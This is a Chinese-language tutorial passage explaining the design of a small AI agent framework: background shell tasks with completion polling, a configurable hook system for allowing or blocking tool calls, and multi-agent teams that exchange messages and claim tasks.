### 9. Background Tasks — Agent 异步下载大文件 ⭐⭐⭐

**第 9 步：LLM 调 TaskCreate → `task_tools.py` store.create() + `.tasks/` 写任务文件 → `runner.py` 后台跑 shell → `disk_output.py` 输出写盘 → `framework.py` TaskPoller 轮询 → Autonomous Agent idle 模式扫描 `.tasks/` → `task_list.py` claim_task() 文件锁抢占 → AgentLoop 注入任务上下文 → 完成后继续扫描或超时 shutdown**

所属文件：`tasks/task_tools.py` — `TaskCreateTool.call()` → `TaskOutputTool.call()` → `TaskStopTool.call()`
        `tasks/runner.py` — `TaskRunner.launch()` → `run_bash()` → `stop()`
        `tasks/framework.py` — `TaskPoller.poll()` → `build_completion_notification()` → `evict_terminal_tasks()`
        `tasks/disk_output.py` — `get_task_output_path()` → `get_task_output()` → `cleanup_task_output()`

LLM 调 TaskCreate 后 `store.create()` 生成 pending 状态的任务，`runner.launch()` 用 `asyncio.create_task()` 后台跑 subprocess（不 await，立即返回 task.id）。stdout 逐行写入 `disk_output.py` 管理的磁盘文件（大输出不炸内存）。Agent Loop 每轮调 `TaskPoller.poll()` 扫描终态任务，`build_completion_notification()` 生成 tool_result 格式通知注入 messages——LLM 下轮就能看到。通知后 3 秒 `evict_terminal_tasks()` 从内存清除。TaskStop 通过 abort event + proc.kill() 双重保险中止任务。

---

#### 三层架构

| 层 | 组件 | 干什么 |
|----|------|--------|
| 工具层 | TaskCreate / TaskOutput / TaskStop | LLM 可调用的工具，创建/查看/停止后台任务 |
| 执行层 | TaskRunner | `asyncio.create_subprocess_shell` 后台跑命令，输出写磁盘 |
| **框架层** | **TaskPoller + framework** | **轮询终态 → 注入通知 → 清理旧任务** |

> 新增的框架层用 **粗体** 标注。这一层是 Task 系统的"发动机"——之前只有工具层和执行层，任务完成了 LLM 不知道。

---

#### 第 1 步：TaskCreate 创建后台任务

[tasks/task_tools.py](tasks/task_tools.py)：

```python
async def call(self, input_data, context):
    task = self.store.create("local_bash", input_data["description"])
    # task.status = "pending" → 已创建，等待运行

    self.runner.launch(                          # 启动后台协程——不 await，不阻塞
        task, command=input_data["command"], cwd=context.working_dir
    )
    # task.status = "running" → 正在运行

    return ToolResult(content=f"Task created: {task.id}")   # 立即返回，Agent 继续其他工作
```

> `asyncio.create_task()` 不等待——创建完就返回。Agent 拿到 task.id 后可以继续处理用户的后续请求。

---

#### 第 2 步：TaskPoller 每轮 LLM 调用前轮询 + 自动通知

[agent/loop.py](agent/loop.py) — `_run_loop()` 每次 LLM 调用前：

```python
while True:
    # ---- 后台任务轮询（每轮都跑） ----
    if self.task_poller:
        self.task_poller.poll_and_inject(context.messages)
    # → context.messages 中自动多了一条 tool_result 通知消息
```

**TaskPoller 内部逻辑**（[tasks/framework.py](tasks/framework.py)）：

```python
class TaskPoller:
    def poll(self) -> List[dict]:
        notifications = []
        for task in self.store.list_all():
            # 终态 + 还没通知过 → 生成通知
            if task.is_terminal() and not task.notified:
                task.notified = True
                notifications.append(build_completion_notification(task))

        # 已通知的终态任务超过 3 秒 → 从内存清除
        evict_terminal_tasks(self.store)
        return notifications

    def poll_and_inject(self, messages):
        """轮询并将通知注入消息列表"""
        notifications = self.poll()
        if notifications:
            messages.extend(notifications)  # LLM 下轮 API 调用就会看到
```

逐轮追踪：

```
第 1 轮: LLM 调 TaskCreate("下载 data.zip") → task.status = "running"

第 2 轮: poll() → 任务还在 running → is_terminal()=False → 跳过 → return []

第 3 轮: 下载完了 → task.status = "completed"
         poll() → is_terminal()=True + notified=False → 生成通知:
         ┌────────────────────────────────────────┐
         │ [Background Task b_abc completed,      │
         │  exit code 0, took 2.3s]               │
         │  Description: 下载 data.zip             │
         │  Use TaskOutput('b_abc') to read output.│
         └────────────────────────────────────────┘
         → 注入 messages → LLM 下轮调用看到 → 调 TaskOutput 读结果

第 4 轮: poll() → notified=True → 跳过 + 终态 >3s → evict 清除 → return []

         任务从内存消失
```

---

#### 第 3 步：TaskOutput 读取任务输出

LLM 收到完成通知后调 TaskOutput 读结果：

```python
async def call(self, input_data, context):
    task = self.store.get(task_id)
    output = self.runner.read_output_file(task_id)  # 读磁盘输出文件
```

> 只有等 TaskPoller 通知后才读，所以不需要 block 等待。

#### 第 4 步：TaskStop 中止 + 清理

LLM 觉得不需要等了，或者用户想取消后台任务时调 TaskStop：

```python
# task_tools.py — TaskStopTool.call()
async def call(self, input_data, context):
    task = self.store.get(task_id)
    self.runner.stop(task_id)  # → abort event.set() → proc.kill()
```

```python
# runner.py — TaskRunner.stop()
def stop(self, task_id):
    abort = self._abort_events.get(task_id)
    if abort:
        abort.set()            # 触发 abort event → run_bash 里的 abort.wait() 立即返回

    proc = self._running.get(task_id)
    if proc:
        proc.kill()            # 直接杀进程，双重保险
```

**例子：**

```
第 1 轮: LLM 调 TaskCreate("npm install") → 后台开始下载依赖
第 2 轮: 用户等得不耐烦了，输入 "算了别装了"
         LLM: "好的，取消安装" → 调 TaskStop(task_id="b_abc")

         runner.stop("b_abc"):
           1. abort.set() → run_bash 内部的 abort.wait() 立即返回
           2. proc.kill() → 直接杀掉 npm 进程

           task.status = "killed"

第 3 轮: TaskPoller.poll()
         → is_terminal()=True, notified=False
         → 生成通知: "[Background Task b_abc was stopped, took 1.2s]"
         → 注入 messages

LLM 看到: "任务 b_abc 已被中止"
用户看到: "安装已取消"
```

---

#### 任务生命周期（完整状态机）

```
TaskCreate 调用
  │
  ▼
pending ──→ running ──┬──→ completed  (exit_code=0)
                       ├──→ failed     (exit_code≠0 or exception)
                       └──→ killed     (TaskStop 调用 or abort)

终态发生后:
  1. TaskPoller 发现 task.is_terminal() and not task.notified
  2. task.notified = True
  3. build_completion_notification() → 注入 messages
  4. LLM 看到通知 → 可调 TaskOutput 读完整结果
  5. 3 秒后 evict_terminal_tasks() 从内存清除
```

---

#### TaskState 关键字段（[tasks/types.py](tasks/types.py)）

```python
@dataclass
class TaskState:
    id: str                    # "b_abc12345"（前缀 b=local_bash, a=local_agent）
    type: str                  # "local_bash" | "local_agent"
    status: str                # "pending" | "running" | "completed" | "failed" | "killed"
    description: str           # "download large file"
    output: str                # 内存中的累积输出
    exit_code: Optional[int]   # 进程退出码
    notified: bool = False     # 是否已发送完成通知
    extra: dict                # {"output_file": "/tmp/mini-agent-tasks/b_xxx.out"}
```

---

#### 完整数据流（从创建到 GC）

```
LLM 调 TaskCreate(command="wget url", kind="bash")
  │
  ▼
task_tools.py: TaskCreateTool.call()
  ├── store.create("local_bash", ...)  → task (pending)
  └── runner.launch(task, command, cwd, timeout)
        └── asyncio.create_task(run_bash())  → task (running)

runner.py: run_bash()
  ├── ensure_output_file(task.id)  → /tmp/mini-agent-tasks/b_xxx.out
  ├── asyncio.create_subprocess_shell(command, stdout=out_f)
  ├── drain_stderr()  → 写入磁盘 + task.append_output()
  └── proc.wait()  → task.mark_completed(exit_code) or mark_failed()

agent/loop.py: 下一轮 _run_loop() 迭代
  ├── TaskPoller.poll_and_inject(messages)
  │     ├── 发现 task.is_terminal() and not task.notified
  │     ├── task.notified = True
  │     ├── notifications.append(build_completion_notification(task))
  │     └── messages.extend(notifications)  ← LLM 下轮 API 调用会看到
  ├── evict_terminal_tasks()  → 3 秒后清除已通知的终态任务
  └── evict_terminal_tasks()  → 通知后 >3s 从内存清除

LLM 看到通知 → 调 TaskOutput(task_id="b_xxx")
  └── task_tools.py: TaskOutputTool.call()
        └── runner.read_output_file(task_id)
```

---
---

```

---

#### 磁盘输出管理 - 大文件不炸内存

[tasks/disk_output.py](tasks/disk_output.py) - 三个函数，解决"后台任务输出太大放不进内存"的问题。

```python
def get_task_output_path(task_id: str) -> str:
    """每个任务一个输出文件: /tmp/mini-agent-tasks/{task_id}.out"""
    tmpdir = os.path.join(tempfile.gettempdir(), "mini-agent-tasks")
    os.makedirs(tmpdir, exist_ok=True)
    return os.path.join(tmpdir, f"{task_id}.out")

def get_task_output(task_id: str, tail_lines: int = 200) -> str:
    """读输出文件的最后 N 行（不会把整个文件加载进内存）"""
    path = get_task_output_path(task_id)
    if not os.path.isfile(path):
        return "[No output file found]"
    ...

def cleanup_task_output(task_id: str) -> None:
    """任务 GC 时删输出文件"""
    path = get_task_output_path(task_id)
    if os.path.isfile(path):
        os.unlink(path)
```

> **设计决策：为什么用文件而不是内存？** Bash 任务可能输出几百 MB。如果存在 task.output 字符串字段里，内存直接炸。写磁盘文件 -> TaskOutput 读尾部，不管输出多大都不会 OOM。

```
输出生命周期:
  TaskCreate -> runner.launch()
    -> ensure_output_file(task_id)  -> 创建空文件
    -> proc.stdout -> 逐行写入文件 + 内存累积最后 10KB 到 task.output

  TaskOutput -> get_task_output(task_id)
    -> tail 读取最后 200 行 -> 返回给 LLM

  任务 GC -> evict_terminal_tasks()
    -> cleanup_task_output(task_id) -> 删文件
```

---

#### Autonomous Agent 自主任务发现

Agent 完成当前任务后不立即退出，而是进入 IDLE 状态，通过轮询机制持续寻找新的工作来源。

**三个检查源：**

[agent/loop.py](agent/loop.py) — `_run_loop()` 中 autonomous=True 时：

```python
if not tool_uses and autonomous:
    # 1. 检查 inbox — 来自其他 Agent 的消息
    inbox_msgs = drain_messages(agent_name)
    if inbox_msgs: continue   # 有消息 → 交给 LLM 处理

    # 2. 扫描 .tasks/ 目录 — 找可抢占任务
    task_list = TaskList(working_dir)
    available = task_list.list_available()
    if available:
        claimed = task_list.claim_task(available[0].id, agent_name)
        if claimed:
            inject("[AUTONOMOUS TASK] ...")  # 注入任务上下文
            continue

    # 3. 超时 → shutdown
    idle_cycles += 1
    if idle_cycles >= MAX_IDLE_CYCLES:
        return  # 无任务即退出
```

**任务抢占（claim）：**

[tasks/task_list.py](tasks/task_list.py) — `claim_task()` 先读后写防止并发：

```python
def claim_task(self, task_id, agent_name):
    task = self.get_task(task_id)
    # 检查可抢占：pending + 无 owner + 依赖已满足
    if task.status != "pending" or task.owner: return None
    for bid in task.blocked_by:
        if not is_completed(bid): return None

    # 写 owner + 标记 running
    task.owner = agent_name
    task.status = "running"
    self._write_task(task)

    # 验证抢占成功（防并发覆盖）
    verified = self.get_task(task_id)
    return verified if verified.owner == agent_name else None
```

**任务依赖：** `blocked_by` 字段列出必须先行完成的任务 ID。`list_available()` 自动过滤依赖未满足的任务。

**TaskListTool + TaskUpdateTool：** LLM 主动扫描和管理任务的两个工具。TaskList(filter="available") 找可抢占任务，TaskUpdate(task_id, action="claim") 抢占，TaskUpdate(task_id, action="complete") 标记完成。

**完整流程：**

```
Agent 完成任务 → 进入 IDLE
  Cycle 1: inbox 空, .tasks/ 扫描 → 找到 task_a (pending, 无 owner)
           → claim_task("task_a", "worker-1") → 抢占成功
           → 注入 "[AUTONOMOUS TASK] task_a: 修复注册 bug"
           → 回到 WORK 状态 → LLM 执行任务

  task_a 完成 → 又进入 IDLE
  Cycle 1: inbox 空, .tasks/ 扫描 → task_b blocked_by task_a → 跳过
           → task_c (pending, 无 owner) → claim → WORK

  task_c 完成 → IDLE
  Cycle 1-3: inbox 空, .tasks/ 空 → idle_cycles=3 → shutdown
```

---

### 10. Hook System — Agent 生命周期的插件系统 ⭐⭐⭐⭐

**第 10 步：`settings.json` hooks 配置 → `loader.py` load_hook_configs() → `loop.py` 工具执行前调 _run_pre_tool_use_hook() → `engine.py` execute_hooks() 选匹配 matcher → 四种执行方式（command/prompt/agent/http）→ stdout JSON 决策 → allow/deny/block 回流**

所属文件：`hooks/loader.py` — `load_hook_configs()` → `_parse_matchers()` → `_parse_command()`
        `hooks/engine.py` — `execute_hooks()` → `_exec_command()` / `_exec_prompt()` / `_exec_agent()` / `_exec_http()`
        `agent/loop.py` — `_run_pre_tool_use_hook()` → `_run_post_tool_use_hook()`

启动时 `load_hook_configs()` 从 settings.json 解析所有 hook 事件配置为 `Dict[HookEvent, List[HookMatcher]]`。Agent Loop 在工具执行前调 `_run_pre_tool_use_hook()`，传入 HookInput（事件名、工具名、参数），`execute_hooks()` 筛选 matcher 匹配当前工具名的 HookMatcher，逐个执行 HookCommand（command 走子进程 stdin/stdout JSON、prompt 调 LLM 评估、agent 启子 AgentLoop、http 发 POST）。第一个返回 allow/deny/block 的 hook 终止后续执行。四个子系统：async_registry 管理异步 hook 的进程注册+轮询+超时回收；config_manager 提供事件元数据+分组+配置快照；session_hooks 管理会话级临时 hook；frontmatter_hooks 从 SKILL.md 和 Agent 定义中提取 hooks 注册。

---

#### 一句话定义

**Hook 是 Agent 生命周期的"插件插槽"** — 用户可以在 27 个关键事件点（工具执行前/后、权限弹窗前、会话启停…）插入自定义脚本，改变 Agent 行为。hook 可以自动放行/阻止操作，也可以只做日志记录，完全由用户决定。

---

#### 五个组件的分工

| 组件 | 干什么 | 触发时机 |
|------|--------|---------|
| **types.py** | 27 个 HookEvent + 4 种 HookCommand + IO 数据结构 | 被所有其他模块 import |
| **loader.py** | 从 settings.json 读 hooks 配置 → 解析为 `Dict[HookEvent, List[HookMatcher]]` | `main.py` 启动时调一次 |
| **engine.py** | 筛选匹配 hook → 启动子进程/prompt/agent/http → 解析 stdout JSON | hook 事件触发时 |
| **async_registry.py** | 管理异步 hook（后台跑、不阻塞），轮询检查完成状态 | 异步 hook 注册后每轮 LLM 调用前轮询检查 |
| **config_manager.py** | hook 事件元数据（summary/description）、分组、配置快照 | 被 prompt builder / engine 读取 |
| **session_hooks.py** | 会话级临时 hook 存储（内存中，会话结束自动清） | 技能/Agent frontmatter 注册时 |
| **frontmatter_hooks.py** | 从 SKILL.md / Agent 的 YAML frontmatter 中提取并注册 hooks | 技能/Agent 加载时 |

---

#### 第 1 步：settings.json 里定义 hook 配置——"什么时候、匹配什么、跑什么"

[settings.json](settings.json)：

```json
{
  "hooks": {
    "PermissionRequest": [
      {
        "matcher": "Bash",
        "hooks": [
          {
            "type": "command",
            "command": "python .claude/hooks/permission_request.py",
            "timeout": 10
          }
        ]
      }
    ],
    "PreToolUse": [
      {
        "matcher": "Write|Edit",
        "hooks": [
          {
            "type": "command",
            "command": "python .claude/hooks/check_before_write.py",
            "timeout": 5
          }
        ]
      }
    ]
  }
}
```

> **配置三层结构：**
> - **事件名**（`PermissionRequest`、`PreToolUse`...）— "什么时候触发"
> - **matcher**（`"Bash"`、`"Write|Edit"`、`""` 匹配所有）— "匹配哪个工具/事件源"
> - **hooks 列表**（`type` + `command`/`prompt`/`url` + `timeout`）— "跑什么"

**一个 hook 可以被多个事件共用，一个事件可以有多个 matcher，一个 matcher 可以有多个 hook。** 钩子之间按配置顺序执行，谁先返回有效决策谁说了算（命中即停）。

---

#### 第 2 步：loader.py 读 settings.json，翻译成内存结构

[hooks/loader.py:12-36](hooks/loader.py#L12-L36)：

```python
def load_hook_configs(project_root: str) -> Dict[HookEvent, List[HookMatcher]]:
    settings_path = os.path.join(project_root, "settings.json")
    with open(settings_path, "r", encoding="utf-8") as f:
        hooks_config = json.load(f).get("hooks", {})

    result = {}
    for event_name, matchers in hooks_config.items():
        event = HookEvent(event_name)          # 字符串 → 枚举
        parsed = _parse_matchers(matchers)      # 原始 JSON → HookMatcher 对象
        if parsed:
            result[event] = parsed
    return result
```

> `load_hook_configs` 返回 `Dict[HookEvent, List[HookMatcher]]`。每个 `HookMatcher` 包含一个 `matcher` 字符串和 `List[HookCommand]`。这个字典在启动时加载一次，Agent Loop 全程使用。

---

#### 第 3 步：main.py 加载并注入到 AgentLoop

[main.py:160-183](main.py#L160-L183)：

```python
all_hook_configs = load_hook_configs(config.working_dir)  # 读 settings.json → 内存
perm_hook_matchers = all_hook_configs.get(HookEvent.PERMISSION_REQUEST, [])  # 权限用的

# 创建 AgentLoop 时注入:
loop = AgentLoop(
    ...
    hook_configs=all_hook_configs,      # ← 整个 hook 配置字典
    ...
)

# PermissionContext 也拿到 PermissionRequest 的 hook:
permission_context = ToolPermissionContext(..., hook_matchers=perm_hook_matchers)
```

> 数据流：`settings.json → loader.py → main.py → AgentLoop + PermissionContext`。hook 配置通过依赖注入传入——Agent Loop 拿完整的，权限系统只拿 PermissionRequest 的。

---

#### 第 4 步：engine.py — 四种执行方式，一种输出格式

[hooks/engine.py:33-98](hooks/engine.py#L33-L98) — `execute_hooks()` 核心逻辑：

```
execute_hooks(event, hook_input, hook_matchers, match_query):
  │
  ├── 1. 找到 matcher 匹配当前工具名的 HookMatcher
  │      _matcher_matches("Bash", "Bash") → True
  │      _matcher_matches("Write|Edit", "Edit") → True（管道分隔）
  │      _matcher_matches("", anything) → True（空 = 匹配所有）
  │
  ├── 2. if 条件过滤（可选）
  │      if_condition: "Bash(git *)" → 只匹配 git 开头的 Bash 命令
  │
  ├── 3. async 模式 → 后台执行，不阻塞
  │
  └── 4. 同步执行 → 根据 type 选执行方式:
        ├── "command" → shell 子进程（stdin 传 JSON，stdout 读 JSON）
        ├── "prompt"  → 调 LLM 评估（$ARGUMENTS 占位符 → 替换为输入 JSON）
        ├── "agent"   → 启动子 Agent（有 tool_registry 就跑完整 Agent Loop）
        └── "http"    → HTTP POST（JSON body → 读响应 JSON）
```

**四种 HookCommand 类型：**

| 类型 | 执行方式 | 适用场景 |
|------|---------|---------|
| **command** | `asyncio.create_subprocess_shell`，stdin 传 JSON，stdout 读 JSON | 本地脚本审计/验证（最常用） |
| **prompt** | 调 Anthropic API，用 LLM 分析 hook_input | 需要语义理解的复杂判断 |
| **agent** | 创建子 AgentLoop，独立上下文跑完整对话 | 多步骤验证/修改流程   |
| **http** | `urllib` POST JSON，读响应 | 外部服务通知/审计 |

---

#### 第 5 步：命令 hook 的数据交换协议——stdin 进 JSON，stdout 出 JSON

[hooks/engine.py:130-174](hooks/engine.py#L130-L174) — `_exec_command()`：

```python
# 1. 把 hook 事件信息序列化成 JSON
input_json = _build_input_json(event, hook_input)
# → {"hook_event_name":"PreToolUse","tool_name":"Write","tool_input":{...},...}

# 2. 启动子进程，把 JSON 写进 stdin
proc = await asyncio.create_subprocess_shell(
    cmd.command, stdin=PIPE, stdout=PIPE, stderr=PIPE
)
stdout_bytes, _ = await proc.communicate(input=input_json.encode("utf-8"))

# 3. 解析子进程 stdout 为 JSON
stdout_str = stdout_bytes.decode("utf-8").strip()
output = _parse_output(stdout_str)
```

> 子进程通过 **stdin** 收到完整的 hook 上下文（事件名、工具名、参数、工作目录…），通过 **stdout** 返回决策。这是 hook 和 Agent 之间的唯一通信协议。

**子进程返回的 JSON 格式**（[hooks/engine.py:389-445](hooks/engine.py#L389-L445) `_parse_output()`）：

```json
// 标准格式：让 Agent 做决策
{
  "hookSpecificOutput": {
    "decision": {
      "behavior": "allow",
      "message": "文件路径在白名单中",
      "updatedInput": {},
      "updatedPermissions": [{"tool": "Write:config.py", "rule": "allow"}]
    }
  },
  "systemMessage": "已自动放行 config.py 的写入操作",
  "continue": true
}

// 简化格式：只给行为
{"behavior": "deny"}

// 不表态：返回空字符串 → Agent 走默认流程
""
```

> **三种行为：** `"allow"` 放行、`"deny"` 拒绝、`"block"` 阻止并中断 LLM 当前轮。空字符串 = hook 不表态，Agent 继续走权限检查或默认流程。

---

#### 第 6 步：loop.py 中三个 hook 触发点——工具执行生命周期

[agent/loop.py:502-540](agent/loop.py#L502-L540) — `_execute_tool()` 中的 hook 集成：

```python
async def _execute_tool(self, tool_use, context):
    tool_name = tool_use.name
    input_data = tool_use.input

    # ━━━ 触发点 1: PreToolUse（执行前）━━━
    pre_result = await self._run_pre_tool_use_hook(tool_name, input_data, tool_use.id)
    if pre_result and pre_result.behavior == "deny":
        return (tool, ToolResult(is_error=True, content="Hook blocked"))  # 阻止

    # ━━━ 权限检查 ━━
    permission_result = await self._check_permission(tool_name, input_data)
    # ... deny → 返回错误

    # ━━━ 真正执行 ━━
    result = await tool.call(input_data, context)

    # ━━━ 触发点 2: PostToolUse（成功后）━━━
    await self._run_post_tool_use_hook(tool_name, input_data, tool_use.id, result)

    return (tool, result)

    # ━━━ 触发点 3: PostToolUseFailure（异常/权限拒绝时）━━━
    except Exception as e:
        error_result = ToolResult(is_error=True, ...)
        await self._run_post_tool_use_failure_hook(tool_name, input_data, tool_use.id, error_result)
```

> **三个触发点的区别：**
> - **PreToolUse** → hook 可以在工具执行前**阻止**（`behavior: "deny"` → 工具不执行）
> - **PostToolUse** → 工具已执行成功，hook 只能**观察**（输出不阻塞流程）
> - **PostToolUseFailure** → 工具执行失败，hook 记录/告警

[agent/loop.py:643-669](agent/loop.py#L643-L669) — `_run_pre_tool_use_hook()` 实现：

```python
async def _run_pre_tool_use_hook(self, tool_name, input_data, tool_use_id):
    matchers = self.hook_configs.get(HookEvent.PRE_TOOL_USE, [])
    if not matchers:
        return None    # ← 没有配置 PreToolUse hook，直接跳过，零开销

    hook_input = HookInput(
        hook_event_name="PreToolUse",
        tool_name=tool_name,
        tool_input=input_data,
        tool_use_id=tool_use_id,
        cwd=self.config.working_dir,
    )

    async for result in execute_hooks(
        HookEvent.PRE_TOOL_USE, hook_input, matchers,
        match_query=tool_name,    # ← 用工具名（"Bash"、"Write"）匹配 matcher
        ...
    ):
        if result.output and result.output.decision:
            d = result.output.decision
            if d.behavior in ("deny", "block"):
                return d   # ← 第一个 deny/block 就停
    return None
```

> ① 先检查有没有配置，没有则直接 return None，零开销。有配置才进 `execute_hooks` → ② 内部按 matcher 匹配当前工具 → ③ 匹配到的 hook stdout 返回 deny/block → 框架阻止工具执行。第一个 deny/block 就停，后续 hook 不再跑。


---

#### 第 7 步：异步 hook——跑在后台不阻塞

[hooks/async_registry.py](hooks/async_registry.py)：

```python
# settings.json 中配置 async: true 的 hook：
#   engine.py 检测到 async_mode → asyncio.create_task() 丢后台 → 立即返回
#   async_registry 把进程对象存入 _pending_hooks 字典

# 每轮 Agent Loop 开始时：
#   check_for_async_hook_responses() → 遍历 _pending_hooks
#     → 检查进程 returncode（None = 还在跑）
#     → 已完成 → 读 stdout → 解析 JSON 响应 → 标记 response_attachment_sent
#     → 超时 → kill 进程 → 移除

# 会话结束时：
#   finalize_pending_async_hooks() → kill 所有还在跑的 → 清空注册表
```

> 异步 hook 的设计：**不阻塞 Agent，但结果也不会丢失**。`async: true` 的 hook 启动后立即返回（Agent 不等它），但 `async_registry` 持续监控。等 hook 跑完了，下一轮 Agent Loop 轮询时会发现结果并注入消息列表。

---

#### 第 8 步：会话级临时 hook——技能和 Agent 自带 hook

除了 `settings.json` 的持久化 hook，还有两种临时 hook，存在内存中：

**Session Hook**（[hooks/session_hooks.py](hooks/session_hooks.py)）— 会话期间的临时 hook：
```python
# SKILL.md frontmatter 里可以写 hooks:
# ---
# name: my-skill
# hooks:
#   PreToolUse:
#     - matcher: "Write"
#       hooks:
#         - type: command
#           command: "python validate.py"
# ---

# 技能加载时 → register_skill_hooks() → add_session_hook()
# 会话结束时      → clear_session_hooks()
```

**Function Hook**（[hooks/session_hooks.py:110-151](hooks/session_hooks.py#L110-L151)）— Python 回调函数 hook：
```python
# 添加一个函数回调 hook（不需要子进程）:
add_function_hook(
    session_id="abc",
    event="PreToolUse",
    matcher="Write",
    callback=lambda input: print(f"About to write: {input.tool_input['file_path']}"),
    error_message="Write validation failed",
)
```

> **三种 hook 来源的层次：**
> - `settings.json` → 持久化，跨会话生效（用户配置）
> - Session Hook → 临时，当前会话生效（技能/Agent 自带）
> - Function Hook → 临时，比如任务完成时自动清理临时文件，这是程序自己的内部逻辑，用户根本不需要知道 hook 的存在


#### 27 个 Hook 事件全景

| 分类 | 事件 | 触发时机 | mini-agent 已激活 |
|------|------|---------|:-:|
| **工具** | `PreToolUse` | 工具执行前（可阻止） | ✅ |
| | `PostToolUse` | 工具执行成功后（观察） | ✅ |
| | `PostToolUseFailure` | 工具执行失败后 | ✅ |
| **权限** | `PermissionRequest` | 权限弹窗前（可自动决策） | ✅ |
| | `PermissionDenied` | 权限被拒绝后 | ✅ |
| **会话** | `SessionStart` | 新会话开始 | ✅ |
| | `SessionEnd` | 会话结束 | ✅ |
| **对话** | `UserPromptSubmit` | 用户提交消息 | ✅ |
| | `Stop` | Agent 完成回复前 | ✅ |
| **子Agent** | `SubagentStart` | 子 Agent 启动 | ✅ |
| | `SubagentStop` | 子 Agent 停止 | ✅ |
| **上下文** | `PreCompact` | 压缩前（可阻止） | ✅ |
| **任务** | `TaskCreated` | 后台任务创建 | ✅ |
| | `TaskCompleted` | 后台任务完成 | ✅ |
| **其他** | `Notification` / `StopFailure` / `TeammateIdle` / `Elicitation` / `ElicitationResult` / `ConfigChange` / `WorktreeCreate` / `WorktreeRemove` / `InstructionsLoaded` / `CwdChanged` / `FileChanged` / `Setup` | 各自特定时机 | ❌ (类型已定义) |


---

### 11. Multi-Agent Collaboration — 团队创建 + 消息通信 + 子 Agent 生成 + Autonomous 自主任务发现 ⭐⭐⭐⭐

**第 11 步：LLM 调 TeamCreate → `team_tools.py` 写团队配置 → init_mailbox() 创建 `.claude/mailbox/` JSONL inbox → Agent tool 读 get_current_team() + harness 加载 `.claude/agents/*.md` → spawn 子 AgentLoop + register_agent() 注册到 mailbox → 子 agent 调 SendMessage 写目标 inbox JSONL → `loop.py` 每轮 drain_messages() + shutdown 协议处理 → autonomous idle 扫描 `.tasks/` claim 抢占 → 无任务超时 shutdown → TeamDelete cleanup

所属文件：`tools/team_tools.py` — `TeamCreateTool.call()` → `TeamDeleteTool.call()`
        `tools/agent_tool.py` — `AgentTool.call()` → harness 模式 + mailbox 注册
        `tools/send_message.py` — `SendMessageTool.call()` → 写 JSONL inbox
        `tools/mailbox.py` — `MailboxManager` → JSONL inbox 文件 + RequestStore + 协议消息
        `tools/send_message.py` — `SendMessageTool.call()` → `drain_messages()`

TeamCreate 写团队配置文件到 .claude/teams/{name}/config.json，记录成员列表和 lead agent ID。Agent tool spawn 子 agent 前读 `get_current_team()` 获取当前团队信息，注入到子 agent 的 system prompt 中。子 agent 通过 SendMessage 按名字（不是 UUID）发消息给队友，消息写入目标 inbox 队列。Agent Loop 每轮调 `drain_messages()` 排空 inbox 并注入 messages——LLM 下轮就能看到。TeamDelete 检查非 leader 活跃成员，全部结束后删团队目录。

---

#### 一句话定义

**多 Agent 协作是一个轻量级的消息传递系统** — TeamCreate 创建团队文件记录成员，Agent tool 以 team_name 参数 spawn 子 agent，SendMessage 按名字（不用 UUID）发消息给队友，消息通过 inbox 队列自动投递到 Agent Loop。

---

#### 三个工具的分工

| 工具 | 干什么 | 谁调用 |
|------|--------|--------|
| **TeamCreate** | 写团队配置文件到 .claude/teams/，设置当前团队 | LLM |
| **Agent** | spawn 子 agent（autonomous=true 进入自主任务发现模式） | LLM |
| **SendMessage** | 普通消息 / 广播 / shutdown 协议消息 | LLM / Agent |
| **TaskList** | 扫描 .tasks/ 目录，列出可用任务 | LLM / autonomous Agent |
| **TaskUpdate** | claim 抢占 / complete 完成 / release 释放任务 | LLM / autonomous Agent |
| **TeamDelete** | 检查活跃成员 → 清理团队目录 → 清空当前团队 | LLM |

> SendMessage 用名字而不是 UUID。Autonomous Agent 通过 TaskList + TaskUpdate 自主扫描抢占任务，无需 Leader 分配。

---

#### 第 1 步：TeamCreate — 创建团队

[tools/team_tools.py](tools/team_tools.py) — TeamCreateTool.call()：

```python
async def call(self, input_data, context):
    team_name = input_data["team_name"]
    description = input_data.get("description", "")

    # 检查是否已有 team（一个 leader 只能管一个团队）
    if _current_team:
        return ToolResult(content="Already leading team...", is_error=True)

    # 生成唯一名称（如果已存在则加随机后缀）
    final_name = team_name
    if _read_team_file(team_name):
        suffix = os.urandom(3).hex()
        final_name = f"{team_name}-{suffix}"

    # 写团队配置文件
    team_file = {
        "name": final_name,
        "description": description,
        "createdAt": int(time.time() * 1000),
        "leadAgentId": f"team-lead@{final_name}",
        "members": [
            {
                "agentId": f"team-lead@{final_name}",
                "name": "team-lead",
                "joinedAt": int(time.time() * 1000),
                "cwd": os.getcwd(),
            },
        ],
    }
    _write_team_file(final_name, team_file)
    set_current_team({"team_name": final_name, ...})

    return ToolResult(content=f"Team created: {final_name}\n"
                              f"Use Agent tool with team_name=\"{final_name}\" to spawn teammates")
```

> 团队配置文件存在 .claude/teams/{name}/config.json。不是内存中的临时结构——进程重启后团队仍然存在。

```
.claude/teams/
├── my-team/
│   └── config.json    → {"name": "my-team", "members": [...], "leadAgentId": "..."}
└── my-team-a3f2/
    └── config.json    → 重名时自动加随机后缀
```

---

#### 第 2 步：Agent tool — spawn 队友

[tools/agent_tool.py](tools/agent_tool.py) — `AgentTool.call()`，harness 优先模式：

```python
async def call(self, input_data, context):
    description = input_data["description"]
    prompt = input_data["prompt"]
    subagent_type = input_data.get("subagent_type", "")

    # 读取当前团队信息，注入到子 agent 的系统提示中
    from tools.team_tools import get_current_team
    team = get_current_team()
    team_context = ""
    if team:
        team_context = (
            f"\n\nYou are part of team \"{team.get('team_name')}\". "
            f"Use SendMessage to communicate with teammates by name."
        )

    # ━━━ Harness 模式：尝试加载 .claude/agents/{type}.md ━━━
    agent_def = _load_agent_definition(agents_dir, subagent_type)

    if agent_def:
        # .md 文件存在 → harness 控制 system_prompt（LLM 碰不了）
        system_prompt = agent_def["body"] + team_context
    else:
        # .md 文件不存在 → 回退，主 Agent 临时编写 prompt
        system_prompt = (
            f"You are a sub-agent. Task: {description}\n\n"
            "Work autonomously..." + team_context
        )

    # 注册 agent frontmatter hooks（从 .md 文件提取）
    if agent_def and agent_def["frontmatter"].get("hooks"):
        register_agent_hooks(agent_id=agent_id,
                             agent_frontmatter={"hooks": agent_def["frontmatter"]["hooks"]},
                             agent_name=subagent_type)

    # 创建子 AgentLoop —— 独立的对话上下文
    sub_loop = AgentLoop(self._config, self._tool_registry)

    all_output = []
    async for chunk in sub_loop.run(
        user_message=prompt,      # ← 主 Agent 给的任务描述
        system_prompt=system_prompt,  # ← harness 或主 Agent 写的行为指令
    ):
        all_output.append(chunk)

    return ToolResult(content=f"Sub-agent completed: {description}\n\n{result}")
